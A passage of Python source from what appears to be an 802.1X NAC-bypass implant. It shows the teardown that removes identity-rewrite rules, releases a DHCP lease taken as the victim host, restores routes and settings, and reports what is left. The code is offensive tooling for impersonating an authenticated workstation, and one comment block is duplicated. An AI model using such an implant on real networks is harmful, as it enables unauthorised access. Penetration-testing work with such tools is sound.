        # while this answered `[]` and the operator's record said the
        # device was clean.
        # **Every candidate, not one derived from a single chain.**
        # `_rewritten_identity` answers only on the whole fingerprint,
        # because it decides a *delete*; this decides a *report*, where
        # naming a MAC that turns out to be somebody else's costs a
        # sentence and missing one costs the promise. Measured: with
        # this rung's outbound half flushed, the fingerprint is gone and
        # the single-chain derivation answered None over four live rules
        # under the host's MAC -- `torn-down`, with nothing named.
        # **Every candidate, not one derived from a single chain.**
        # `_rewritten_identity` answers only on the whole fingerprint,
        # because it decides a *delete*; this decides a *report*, where
        # naming a MAC that turns out to be somebody else's costs a
        # sentence and missing one costs the promise. Measured: with
        # this rung's outbound half flushed the fingerprint is gone, and
        # the single-chain derivation answered None over four live rules
        # under the host's MAC -- `torn-down`, with nothing named.
        marks = [mark for mark in [(self.victim_mac or "").lower()] if mark]
        if not marks:
            marks = self._identity_marks()
        left = []
        for command, _kind, name in self._RULE_CHAINS:
            if not marks:
                # Nothing was written under an identity this object does
                # not have, and searching for the string "None" would
                # match a chain that merely mentions it.
                continue
            try:
                r = _run(command, check=False)
            except (OSError, subprocess.SubprocessError) as exc:
                logger.debug("%s could not be read: %s", command, exc)
                continue
            if r is None or r.returncode != 0:
                # **Unknown is not absent**, the ruling this file makes
                # about the main table: a chain that could not be read
                # cannot clear the device. `xtables` lock contention
                # against this implant's own sniffer is the ordinary
                # cause, and it answered "nothing left here".
                left.append(
                    "%s could not be read (%s), so nothing here can say "
                    "whether this device is still rewriting traffic "
                    "under the host's identity"
                    % (name, (r.stderr or "").strip() if r is not None
                       else "no answer"))
                continue
            for mark in marks:
                if mark in (r.stdout or ""):
                    left.append(
                        "%s still names %s, so this device is still "
                        "rewriting traffic under the host's identity"
                        % (name, mark))
        return left

    def stop(self):
        """Remove all rewrite rules and restore original state.

        **What did not come off is kept, and said.** `_run_quiet`
        answers a bool and every command here that undoes the *identity*
        threw it away, zeroed its own `_*_taken` field, and fell through
        to one unconditional "original MAC restored, bridge transparent".
        Measured on a real kernel, with the bridge wearing the victim's
        MAC and its address and the kernel refusing the restore: the
        bridge kept both, the log claimed otherwise,
        `_stop_the_sequence` answered `torn-down`, the operator clause
        said "has been torn down", and because every field was cleared a
        second `stop()` could put nothing back.

        That is the one irreversible rung leaving the device wearing an
        authenticated workstation's MAC *and* its IP on an 802.1X port
        -- a second address on a port that has seen one, which this file
        calls a NAC violation -- with three records saying it did not.
        `_route_displaced` three screens down already carries the
        ruling: "a route the teardown cannot put back must not be one it
        claims to have kept, and the only way to keep that promise
        against a printer nobody here controls is to look at what the
        kernel said." It was applied to the routes and to nothing else.
        """
        self._running = False
        # **Before the lock**, with `_running`, so that a reconcile
        # waiting out its tick returns at once instead of re-adding the
        # six rules behind this teardown's back.
        self._stopped.set()
        logger.info("Tearing down NAC bypass rules")
        # What is still on the bridge when this returns. Read by
        # `main.py:_stop_the_sequence`, which turns a non-empty list into
        # its `"failed"` answer -- an answer that already existed and was
        # reachable only when `stop()` *raised*.
        # **One teardown at a time.** Two can overlap: `_run_sequence`
        # calls `stop()` when `configure_network` fails, that `stop()`
        # runs `dhclient -r` under a 90 s timeout, and the rung-4
        # poller's deadline then calls `stop()` again from its own
        # thread. Measured on a real kernel with a slow release: the
        # second entry reset this list, both appended to it, and the
        # operator was told **two** things were left where one was --
        # and two `dhclient -r` ran for one lease against one `-pf`
        # file. The lock makes the second wait for the first, which
        # then finds nothing left to undo and says so.
        with self._teardown_lock:
            return self._stop_once()

    def _stop_once(self):
        """One teardown, holding `_teardown_lock`. See `stop`."""
        self._teardown_left = []

        # **By name, not by flushing the table.** `ebtables -t nat -F`
        # and `iptables -t nat -F` took every NAT rule on the device --
        # an operator's MASQUERADE for their own uplink, a DNAT for a
        # listener -- and nothing here could put one back, while the
        # answer said the sequence had been restored.
        # **All six, in all three chains, by their shape** -- and so
        # a *previous boot's* six as well, which is the delete no spec
        # rebuilt from this object's fields could make. See
        # `_sweep_own_rules`.
        self._drop_own_nat_rules()
        # **And then the tables are asked.** The six deletes above are
        # the only teardown steps whose answer this method cannot read
        # -- measured, a `-D` exits 1 with the same sentence whether the
        # rule was absent or could not be removed -- so the question is
        # put to the chains instead. See `_identity_rules_left`.
        self._teardown_left.extend(self._identity_rules_left())
        # **And a chain the sweep could not read reaches the answer,
        # not only `status`.** `main.py` turns a non-empty list into
        # `"failed"`; `status["blind"]` has no production reader at
        # all, so an unreadable chain was a teardown that answered
        # clean over rules it had not been able to look for.
        for name in self._sweep_blind:
            self._teardown_left.append(
                "%s could not be read, so this teardown could not look "
                "for its own rules in it" % name)

        # ── The other half of the identity: the address ──
        #
        # `configure_network` gives the bridge the host's own IP and
        # default route, or asks DHCP for a lease as that host. Nothing
        # here undid any of it, and `ip link set <bridge> down` does not
        # drop an IPv4 address -- so after a teardown whose own line says
        # "bridge transparent" the implant still answered ARP for the
        # authenticated workstation's address under a second MAC and
        # sourced its traffic from it. That is this page's own definition
        # of a NAC violation, produced by the teardown meant to avoid
        # one.
        #
        # Exactly what was added, in the reverse order, and while the
        # bridge still wears the host's MAC: a DHCP release has to come
        # from the address that holds the lease.
        if self._lease_taken:
            # Releases the lease and ends the detached client, which was
            # renewing for the life of the device. The release may not
            # reach the server -- `_go_silent`'s rules may still be in --
            # and that is the smaller residue: a lease held until it
            # expires, against a client that renews for ever. The pid
            # and lease files are this client's own, so this cannot end
            # the radio rung's client instead, which is what the shared
            # defaults did.
            # **Bounded, like the acquire.** `_run_quiet`'s own
            # docstring says `timeout` is for "the one command here that
            # waits on the network: `dhclient` in the foreground ... a
            # `subprocess.run` with no deadline cannot be interrupted at
            # all, so a wedged client would leave the identity
            # half-taken for ever." The acquire passes it; this release
            # did not, so a wedged release blocked the teardown past
            # the unit's `TimeoutStopSec` and systemd killed it in the
            # middle.
            # **And whose pid that file names is checked first.** The
            # private `-pf` exists so this cannot end the radio rung's
            # client, which the shared default did; a *stale* file plus
            # pid reuse re-opens exactly that, and `/run` survives a
            # unit restart. Measured: `dhclient -r -pf <file>` naming an
            # unrelated `sleep` killed it and exited 0.
            if not _pid_file_names_a_client(_NAC_DHCP_PID):
                logger.warning(
                    "nac_bypass: %s does not name a running dhclient, so "
                    "no release was asked for -- a lease this rung holds "
                    "may stay allocated until it expires, and killing "
                    "whatever else now owns that pid is the worse of the "
                    "two", _NAC_DHCP_PID)
                self._teardown_left.append(
                    "the DHCP lease taken as the host was not released: "
                    "%s no longer names a dhclient" % _NAC_DHCP_PID)
            elif _run_quiet(
                f"dhclient -r -cf /dev/null -sf /bin/true "
                f"-pf {_NAC_DHCP_PID} "
                f"-lf {_NAC_DHCP_LEASE} {self.bridge}",
                timeout=_NAC_DHCP_TIMEOUT,
            ):
                self._lease_taken = False
            else:
                self._teardown_left.append(
                    "the DHCP lease taken as the host is not released, and "
                    "this rung's client may still be renewing it")
        if self._route_taken:
            # **The same question the loop below asks, for the branch
            # that actually runs in the field.** This recorded residue
            # from `_run_quiet`'s exit status, which is the thing the
            # readback exists to replace -- and the readback was wired
            # only into the loop twenty lines down, which this file
            # declares unreachable in production. So the live path kept
            # the defect the fix was for. Measured on a real bridge:
            # after anything replaces this rung's default, its `del`
            # answers "RTNETLINK answers: No such process" and the
            # teardown recorded "the default route this rung added
            # through br0 is still in the main table" about a route
            # that was gone, kept `_route_taken`, and so answered
            # `failed` on every later stop.
            _run_quiet(f"ip route del default via {self._route_taken} "
                       f"dev {self.bridge}")
            if self._routes_a_default_through(self._route_taken):
                # **And the sentence names the gateway**, as the loop's
                # does. An operator reading `_teardown_left` from the
                # path that runs could not tell which route was left.
                self._teardown_left.append(
                    "the default route this rung added through %s via %s is "
                    "still in the main table"
                    % (self.bridge, self._route_taken))
            else:
                if self._route_taken in self._routes_taken:
                    self._routes_taken.remove(self._route_taken)
                self._route_taken = None
        # **And every other gateway this object remembers.** `stop()`
        # deleted only `_route_taken`, the newest, while
        # `_adopt_displaced` filters on the whole of `_routes_taken` --
        # so an older entry was excluded from the ledger for ever *and*
        # never deleted from the kernel, with nothing naming it in
        # `_teardown_left`. One field got the fix and its sibling list
        # did not, which is this review's commonest species.
        #
        # **The kernel is read back, which is this file's own rule.**
        # The first version of this loop recorded residue from the
        # `del`'s exit status, and `configure_network` installs its
        # route with `ip route replace` -- which *removes* the older
        # default. Measured on a real bridge: after two climbs with
        # different gateways the first route is already gone, the `del`
        # answers "RTNETLINK answers: No such process" with exit 2, and
        # the loop then logged "this implant is NOT transparent" about a
        # route that was not there, left `_phase` at `"failed"` and
        # `_installed` true, and kept the gateway so **every later stop
        # repeated it**. That is "the teardown could never converge" --
        # the harm `_adopt_displaced` exists to prevent -- manufactured
        # by the guard added to prevent it. An exit status is a
        # statement about a command; what is in the table is a question
        # for the table.
        #
        # **Unreachable in production today, and kept anyway.** Checked:
        # `main.py` builds `NACBypass` at two places and each calls
        # `start()` once, `_run_sequence` calls `configure_network`
        # once, so the list holds at most one gateway in the field and
        # this loop has nothing to do. It is here because the filter
        # that reads the list is general, and a filter wider than the
        # teardown that undoes it is exactly how a route becomes
        # invisible residue. Saying which half is live is better than
        # letting the two drift.
        #
        # Before the bridge bounce below, deliberately: after it every
        # route on the bridge is gone and every gateway would read as
        # residue.
        for gateway in list(self._routes_taken):
            if gateway == self._route_taken:
                continue        # named above, and its refusal recorded
            _run_quiet(f"ip route del default via {gateway} "
                       f"dev {self.bridge}")
            if self._routes_a_default_through(gateway):
                self._teardown_left.append(
                    "the default route this rung added through %s via %s is "
                    "still in the main table" % (self.bridge, gateway))
            else:
                self._routes_taken.remove(gateway)
        if self._address_taken:
            # **The table, not the exit status**, which is the ruling
            # the route delete four lines up already follows: *"an exit
            # status is a statement about a command; what is in the
            # table is a question for the table"*. `ip addr del`
            # answers exit 2 with `Error: ipv4: Address not found.` for
            # an address that is already gone -- measured -- and
            # `watchdog.restart_bridge` deletes and re-adds the bridge,
            # which takes every address with it. So the record said
            # `failed` for ever about an address that was not there,
            # `_installed` went back to True, and every later `stop()`
            # repeated it.
            #
            # And the sentence named the wrong thing: with the static
            # arm gone this is **always** this implant's own lease, not
            # the host's address -- a lease equal to the host's is
            # refused one phase earlier.
            _run_quiet(f"ip addr del {self._address_taken} dev {self.bridge}")
            if self._address_taken.split("/")[0] in self._bridge_addresses():
                self._teardown_left.append(
                    "%s -- the address this rung leased as the host -- is "
                    "still on %s" % (self._address_taken, self.bridge))
            else:
                self._address_taken = None
        # Restore bridge-nf-call-iptables to **what it was**, not to the
        # transparent-bridging default: an operator who had it on had it
        # turned off by this line, on every rung-4 attempt including the
        # refused ones. Unreadable at the time it was raised means
        # nothing is written back, which is the same rule the IPv6
        # setting above follows.
        if self._bridge_nf_was is not None:
            # **And its answer is read, like the four above.** This was
            # the one restoring step in `stop()` with no record of any
            # kind: `_run_quiet`'s bool discarded, the field zeroed, and
            # not even a warning -- on a device where `sysctl` may not
            # be installed at all, which `_run_quiet`'s own docstring
            # names. An operator who had `bridge-nf-call-iptables` on
            # kept this rung's value for ever, and the rule two screens
            # up is "a teardown puts a setting back, it does not choose
            # one".
            if _run_quiet("sysctl -w net.bridge.bridge-nf-call-iptables=%s"
                          % self._bridge_nf_was):
                self._bridge_nf_was = None
            else:
                self._teardown_left.append(
                    "net.bridge.bridge-nf-call-iptables is still this "
                    "rung's value and not the %r it had"
                    % self._bridge_nf_was)
        try:
            from pathlib import Path
            state = Path("/tmp/.raccoon_bridge_nf_state")
            if state.exists():
                state.unlink()
        except Exception:
            pass

        # **No MAC to put back, and no bounce.** The bridge keeps its
        # own MAC now -- `ip link set dev <bridge> address <victim>`
        # took the authenticated host off the network entirely,
        # measured at 100% packet loss against 0% either side of it --
        # so there is nothing here to restore, no `ip link set down`,
        # and none of the collateral that bounce needed guarding
        # against: the bridge's own routes, the member devices' IPv6
        # addresses and their `keep_addr_on_down` settings all stay
        # where they are. The route ledger below is kept, because
        # `configure_network`'s `ip route replace default` still
        # displaces one.
        self._adopt_displaced("stop")


        # **And the default routes this sequence displaced, last of the
        # three.** `ip route replace default` deleted one silently and
        # `ip link set <bridge> down` deleted every route through the
        # bridge -- so without this the teardown left the device with no
        # way off the box at all. After the bounce above and not before
        # it, because that bounce deletes them again: the first form of
        # this restored the right routes three commands too early and
        # measured as having done nothing.
        #
        # **The exit status is read.** `_run_quiet` swallows it, and two
        # whole families of spec were refused by the kernel for a year
        # of review rounds while this logged that the bridge was
        # transparent again: a route the teardown cannot put back must
        # not be one it claims to have kept, and the only way to keep
        # that promise against a printer nobody here controls is to look
        # at what the kernel said.
        kept = []
        for flag, route in self._route_displaced:
            command = ("ip %sroute replace %s"
                       % (flag + " " if flag else "", route))
            try:
                done = _run(command, check=False)
            except Exception as exc:                # pragma: no cover
                logger.warning(
                    "nac_bypass: `%s` could not be run, so this route is "
                    "not back: %s", command, exc)
                self._teardown_left.append(
                    "the route %r this sequence displaced is not back" % route)
                kept.append((flag, route))
                continue
            if done.returncode != 0:
                logger.warning(
                    "nac_bypass: the teardown could not put the route %r "
                    "back -- `%s` answered %s. That route is gone until "
                    "something else re-adds it",
                    route, command, (done.stderr or "").strip()
                    or "exit %d" % done.returncode)
                # **And it reaches the answer, not only the log.** This
                # loop is the precedent `stop()`'s own docstring cites
                # -- "a route the teardown cannot put back must not be
                # one it claims to have kept" -- and it read the exit
                # status, warned, and then cleared the whole list and
                # let `_stop_the_sequence` answer `torn-down`. So the
                # ruling was applied to the *log* here and to the
                # *answer* nowhere, and on a drop box the displaced
                # route is the host's own default: a refused replay with
                # `_route_taken` already deleted leaves the device with
                # no way off the box at all, under "has been torn down"
                # in the one durable record of an irreversible move.
                # Measured on a real kernel, and the mutation that kept
                # the list survived 141 tests.
                self._teardown_left.append(
                    "the route %r this sequence displaced is not back" % route)
                kept.append((flag, route))
        # Only the legs that replayed are forgotten, so a later stop
        # tries the rest rather than nothing.
        self._route_displaced = kept
        # **And IPv6 goes back on the member ports.** See
        # `apply_rewrite_rules`: it is turned off for the life of the
        # bypass so that neither port can send a neighbour or multicast
        # frame under its own MAC, which no rule of this rung's can
        # reach. A value this teardown cannot restore is named, because
        # an operator who finds IPv6 dead on a port needs to know why.
        if self._ipv6_was:
            left = {}
            for device, was in sorted(self._ipv6_was.items()):
                if _ipv6_write(device, was):
                    continue
                now = _ipv6_read(device)
                if now == was:
                    # The kernel already agrees, which is the answer
                    # that settles it -- the write may have been
                    # refused over a value that is already right.
                    continue
                left[device] = was
                self._teardown_left.append(
                    "IPv6 is still off on %s, which this rung turned off "
                    "and cannot turn back on" % device)
            self._ipv6_was = left or None

        # **Nothing to put back here any more.** Two blocks stood in
        # this place: one naming the devices whose `keep_addr_on_down`
        # could not be read, and one restoring that setting. Both
        # existed because this rung bounced the bridge to change its
        # MAC, and `ip link set <bridge> down` drops the global IPv6
        # addresses of the bridge and of every device that goes down
        # with it. The bridge keeps its own MAC now and this sequence
        # bounces nothing, so there is no setting to raise and none to
        # restore. `watchdog.restart_bridge` still deletes and re-adds
        # the bridge, and that hazard is its own; it is not this rung's
        # to guard.


        # Re-enable EAPOL forwarding (was not flushed from filter table)
        #
        # **Guarded, because `_go_live()` is below it.** This calls
        # `_run` directly, which raises when the binary is missing, and a
        # raise here would leave this implant's own output dropped on
        # both interfaces for good -- the state the line below exists to
        # undo. The downstream host losing EAPOL forwarding is bad; the
        # implant losing its own egress with no way back is worse.
        try:
            self.enable_eapol_forwarding()
        except Exception as exc:
            logger.error(
                "nac_bypass: EAPOL forwarding could not be re-enabled (%s), "
                "so the downstream host may not re-authenticate; the rest of "
                "the teardown continues", exc)

        # **And let this implant's own traffic out again, last of all.**
        # `_go_silent`'s four OUTPUT DROPs are in the *filter* tables,
        # which nothing above flushes -- `-t nat` is a different table --
        # so every caller of `stop()` that was not `apply_rewrite_rules`
        # left them behind: an implant whose own output was dropped on
        # both interfaces, for good, by the teardown that was meant to
        # put it back. Last rather than first because `_go_silent` exists
        # to keep traffic off the wire while the bridge is wearing the
        # host's address, and the restore of this implant's own MAC is
        # three lines above.
        self._go_live()

        if self._teardown_left:
            # **Not `idle`.** `status` reports the phase and nothing
            # else about this, so after a failed teardown it read
            # exactly like a clean one and like an object that never
            # started -- on a bridge still wearing the host's MAC and
            # its IP.
            self._phase = "failed"
            self._installed = True
            logger.error(
                "nac_bypass: the teardown could not undo %d of the things it "
                "installed, so this implant is NOT transparent: %s. The "
                "fields naming them are kept, so a later stop can try "
                "again",
                len(self._teardown_left), "; ".join(self._teardown_left))
            return
        self._phase = "idle"
        self._installed = False
        logger.info("NAC bypass rules cleared, the bridge forwards "
                    "untouched")

    @property
    def status(self) -> dict:
        return {
            "phase": self._phase,
            "victim_mac": self.victim_mac,
            "victim_ip": self.victim_ip,
            # What DHCP said the router is, which is the only thing
            # that ever points this implant off the segment.
            "router": self._route_taken,
            # **And what the kernel last said, which this had none
            # of.** Measured: after `watchdog.restart_bridge` deleted
            # and re-added the bridge -- lease, address and default
            # route gone with it, and the six rules pointing at a MAC
            # no device wore -- this answered `phase: active` with a
            # router it had no route to, and nothing in the implant
            # observed otherwise. Every field below is what `reconcile`
            # read from the kernel on its last pass, so a reader can
            # tell "working" from "was working once".
            #
            # `intact` is the whole question in one bool, and None
            # until the first pass: no reading yet is not a verdict.
            "address": self._address_taken,
            "covered": list(self._covered),
            "uncovered": list(self._uncovered),
            "rules": self._rules_seen,
            "chains": dict(self._chains_seen),
            # Named rather than folded into `intact`, where it was
            # redundant: a chain that could not be read contributes no
            # rules, so the count already falls short of what this rung
            # installed. An operator still needs to know *which* chain
            # went unread -- `xtables` lock contention against this
            # device's own sniffer is the ordinary cause.
            "blind": list(self._sweep_blind),
            # **Whether the default route was there when the kernel was
            # last asked.** `router` names the gateway this rung took;
            # this says whether a route through it still exists, which
            # an operator could not read anywhere before -- and which
            # makes the term `_intact` decides on observable rather
            # than only inferable from the verdict.
            "route": self._route_present,
            "rekeyed": self._rekeyed,
            "checked": self._reconciled_at,
            "drift": list(self._drift),
            "intact": self._intact(),
        }

    def _incomplete(self, found):
        """End a pass that could not read everything, honestly.

        **Because the first form left the last pass's reading in
        place.** Both early returns moved `checked` and left
        `_chains_seen`, `_covered` and `_route_present` as the previous
        pass had found them -- so a bridge that had just been deleted
        read `intact: true` with a timestamp saying it had been checked
        this second. Measured, driving the real object with
        `_bridge_mac` answering None: `intact=True chains={POSTROUTING:
        2, PREROUTING: 2, OUTPUT: 2}`, which is the state round 63's
        second Critical was about, inside the fix for its sixth
        finding.

        What is still true is reported: the chains were read, so their
        counts are this pass's. What could not be read is **not**
        reported as found -- no address is confirmed covered, and no
        route is confirmed present, so `_intact` answers False on terms
        that are about this pass rather than the last one.
        """
        self._rules_seen = len(found)
        self._chains_seen = {
            name: sum(1 for _d, _l, n in found if n == name)
            for _r, _d, name, _na, _ny in self._rule_sweeps()}
        self._covered = []
        self._uncovered = []
        self._route_present = False
        self._reconciled_at = time.time()

    def _intact(self):
        """Is this rung still what it installed? None before the first pass.

        Every term is the kernel's answer from `reconcile`'s last pass:
        the four rules plus a pair per covered address are in the
        chains, every address the bridge holds has its inbound pair,
        and the address and route this rung uses are there. A chain
        that could not be read needs no term of its own -- it
        contributes no rules, so the count falls short by itself; it is
        reported as `blind` instead. A `False` here with `phase == "active"` is exactly the
        state that had no name before -- the bridge bounced, or the boot
        re-randomised its MAC, and the record said the rung was working.
        """
        if self._reconciled_at is None:
            return None
        chains = self._chains_seen or {}
        return bool(
            chains.get("ebtables nat POSTROUTING") == 2
            and chains.get("arptables OUTPUT") == 2
            and chains.get("ebtables nat PREROUTING")
            == 2 * len(self._covered)
            and not self._uncovered
            and self._address_taken
            and self._address_taken.split("/")[0] in self._covered
            and self._route_present)
